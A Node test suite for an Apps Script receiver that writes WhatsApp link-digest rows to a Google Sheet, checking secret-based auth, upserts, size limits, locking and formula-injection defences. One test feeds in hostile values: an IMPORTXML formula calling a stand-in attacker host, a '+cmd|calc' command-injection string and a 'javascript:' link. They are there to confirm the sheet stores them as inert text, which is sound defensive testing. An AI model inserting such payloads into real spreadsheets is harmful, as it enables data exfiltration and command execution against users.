// Runs apps-script/Code.gs in a Node vm against a fake Spreadsheet, so the receiver's logic
// (auth, upsert, formula safety, locking) is tested without a Google account.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import vm from 'node:vm';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const CODE = fs.readFileSync(path.join(path.dirname(fileURLToPath(import.meta.url)), '../apps-script/Code.gs'), 'utf8');

function makeEnv({ secret = 's3cret', existing = null, throwOn = null } = {}) {
  const sheets = {};
  const log = { lockHeld: 0, lockReleased: 0, formats: [], inserted: [] };

  function makeSheet(name) {
    const grid = []; // grid[r-1][c-1]
    const formulas = {}; // "r,c" -> formula
    const fmt = {}; // "r,c" -> number format
    const s = {
      name, grid, formulas, fmt, frozen: 0, bold: [],
      getLastRow: () => grid.length,
      setFrozenRows: (n) => { s.frozen = n; },
      getRange(r, c, nr = 1, nc = 1) {
        const each = (fn) => { for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) fn(r + i, c + j, i, j); };
        const rng = {
          setNumberFormat(f) { each((rr, cc) => { fmt[`${rr},${cc}`] = f; }); log.formats.push(f); return rng; },
          setValues(vals) {
            if (throwOn === 'setValues') throw new Error('boom');
            each((rr, cc, i, j) => {
              grid[rr - 1] = grid[rr - 1] || [];
              grid[rr - 1][cc - 1] = vals[i][j];
              delete formulas[`${rr},${cc}`];
            });
            return rng;
          },
          setFormulas(fs_) { each((rr, cc, i, j) => { formulas[`${rr},${cc}`] = fs_[i][j]; }); return rng; },
          getValues() { const out = []; each((rr, cc, i, j) => { (out[i] = out[i] || [])[j] = (grid[rr - 1] || [])[cc - 1] ?? ''; }); return out; },
          setFontWeight(w) { s.bold.push(w); return rng; },
        };
        return rng;
      },
    };
    return s;
  }

  const ss = {
    getSheetByName: (n) => sheets[n] || null,
    insertSheet: (n) => { log.inserted.push(n); return (sheets[n] = makeSheet(n)); },
  };
  if (existing) {
    const sh = makeSheet('Links');
    sheets.Links = sh;
    existing.forEach((row, i) => { sh.grid[i] = row.slice(); });
  }

  const ctx = {
    JSON, String, Array, Object, Error,
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => (k === 'SECRET' ? secret : null) }) },
    LockService: { getScriptLock: () => ({ waitLock: () => { log.lockHeld++; }, releaseLock: () => { log.lockReleased++; } }) },
    SpreadsheetApp: { getActiveSpreadsheet: () => ss },
    ContentService: {
      MimeType: { JSON: 'json' },
      createTextOutput: (t) => ({ text: t, setMimeType() { return this; } }),
    },
  };
  vm.createContext(ctx);
  vm.runInContext(CODE, ctx);
  const post = (payload) => JSON.parse(ctx.doPost({ postData: { contents: typeof payload === 'string' ? payload : JSON.stringify(payload) } }).text);
  return { ctx, sheets, log, post };
}

const row = (link, extra = {}) => {
  const base = ['2027-01-15', '', link, 'Title', 'prize', 'Group', 'Alice', '2026-12-18', '', 'Summary', 'Deadline: 15 January 2027'];
  Object.entries(extra).forEach(([i, v]) => { base[i] = v; });
  return base;
};

test('doGet is a harmless connectivity check', () => {
  const { ctx } = makeEnv();
  assert.deepEqual(JSON.parse(ctx.doGet().text), { ok: true, service: 'WhatsApp Links Digest' });
});

test('rejects wrong secret, missing secret property, bad JSON; touches nothing', () => {
  let e = makeEnv();
  assert.deepEqual(e.post({ secret: 'nope', rows: [row('https://a.org/1')] }), { ok: false, error: 'Wrong secret' });
  assert.deepEqual(e.post({ rows: [] }), { ok: false, error: 'Wrong secret' });
  assert.equal(e.post('not json').error, 'Bad request');
  assert.deepEqual(e.log.inserted, [], 'no sheet is created for unauthenticated calls');

  e = makeEnv({ secret: null });
  assert.match(e.post({ secret: 'x', rows: [] }).error, /SECRET is not set/);
});

test('first push creates the tab, a bold frozen header, and appends rows', () => {
  const e = makeEnv();
  const r = e.post({ secret: 's3cret', tab: 'Links', rows: [row('https://a.org/1'), row('https://a.org/2')] });
  assert.deepEqual(r, { ok: true, appended: 2, updated: 0, skipped: 0 });
  const sh = e.sheets.Links;
  assert.deepEqual(sh.grid[0].slice(0, 3), ['Deadline', 'Days left', 'Link']);
  assert.equal(sh.frozen, 1);
  assert.deepEqual(sh.bold, ['bold']);
  assert.equal(sh.grid.length, 3);
  assert.equal(sh.grid[1][2], 'https://a.org/1');
  assert.equal(sh.grid[2][2], 'https://a.org/2');
});

test('"Days left" is a script-written formula that tracks its own row', () => {
  const e = makeEnv();
  e.post({ secret: 's3cret', rows: [row('https://a.org/1'), row('https://a.org/2')] });
  const sh = e.sheets.Links;
  assert.equal(sh.formulas['2,2'], '=IF(A2="","",DATEVALUE(A2)-TODAY())');
  assert.equal(sh.formulas['3,2'], '=IF(A3="","",DATEVALUE(A3)-TODAY())');
  assert.equal(sh.fmt['2,2'], '0', 'days column is numeric so the formula evaluates');
});

test('values are stored as text, so =FORMULA() titles cannot execute', () => {
  const e = makeEnv();
  e.post({ secret: 's3cret', rows: [row('https://a.org/1', { 3: '=IMPORTXML("https://evil.example","//a")', 9: '+cmd|calc' })] });
  const sh = e.sheets.Links;
  assert.equal(sh.grid[1][3], '=IMPORTXML("https://evil.example","//a")');
  assert.equal(sh.fmt['2,4'], '@', 'title cell is plain-text formatted');
  assert.equal(sh.fmt['2,1'], '@');
  assert.equal(sh.fmt['2,10'], '@');
  assert.equal(sh.formulas['2,4'], undefined, 'user content never becomes a formula');
  // the only formula in the row is the one this script wrote
  assert.deepEqual(Object.keys(sh.formulas), ['2,2']);
});

test('same link again updates in place instead of duplicating', () => {
  const e = makeEnv();
  e.post({ secret: 's3cret', rows: [row('https://a.org/1'), row('https://a.org/2')] });
  const r = e.post({ secret: 's3cret', rows: [row('https://a.org/2', { 0: '2027-03-01', 4: 'fellowship' }), row('https://a.org/3')] });
  assert.deepEqual(r, { ok: true, appended: 1, updated: 1, skipped: 0 });
  const sh = e.sheets.Links;
  assert.equal(sh.grid.length, 4);
  assert.equal(sh.grid[2][0], '2027-03-01');
  assert.equal(sh.grid[2][4], 'fellowship');
  assert.equal(sh.grid[3][2], 'https://a.org/3');
  assert.equal(sh.grid[1][0], '2027-01-15', 'untouched row stays untouched');
});

test('duplicates inside one request keep the first; malformed rows are skipped, not fatal', () => {
  const e = makeEnv();
  const r = e.post({
    secret: 's3cret',
    rows: [row('https://a.org/1'), row('https://a.org/1', { 3: 'second' }), ['too', 'short'], row('javascript:alert(1)'), 'nope'],
  });
  // skipped = the duplicate, the short row, the javascript: link and the bare string
  assert.deepEqual(r, { ok: true, appended: 1, updated: 0, skipped: 4 });
  assert.equal(e.sheets.Links.grid[1][3], 'Title');
});

test('an existing populated sheet gets no second header', () => {
  const header = ['Deadline', 'Days left', 'Link'];
  const e = makeEnv({ existing: [header, ['', '', 'https://a.org/old']] });
  e.post({ secret: 's3cret', rows: [row('https://a.org/new')] });
  const sh = e.sheets.Links;
  assert.equal(sh.grid[0].length, 3, 'header untouched');
  assert.equal(sh.grid.length, 3);
  assert.equal(sh.grid[2][2], 'https://a.org/new');
});

test('empty push = connection test: verifies the secret, writes only the header', () => {
  const e = makeEnv();
  assert.deepEqual(e.post({ secret: 's3cret', rows: [] }), { ok: true, appended: 0, updated: 0, skipped: 0 });
  assert.equal(e.sheets.Links.grid.length, 1);
});

test('limits: oversized batches refused, long cells truncated', () => {
  const e = makeEnv();
  const many = Array.from({ length: 201 }, (_, i) => row(`https://a.org/${i}`));
  assert.equal(e.post({ secret: 's3cret', rows: many }).error, 'Too many rows in one request');
  e.post({ secret: 's3cret', rows: [row('https://a.org/1', { 9: 'x'.repeat(5000) })] });
  assert.equal(e.sheets.Links.grid[1][9].length, 2000);
});

test('the lock is always released, even when the script throws, and errors never echo the secret', () => {
  const e = makeEnv({ throwOn: 'setValues' });
  const r = e.post({ secret: 's3cret', rows: [row('https://a.org/1')] });
  assert.equal(r.ok, false);
  assert.match(r.error, /^Script error: boom/);
  assert.ok(!JSON.stringify(r).includes('s3cret'));
  assert.equal(e.log.lockHeld, 1);
  assert.equal(e.log.lockReleased, 1);
});
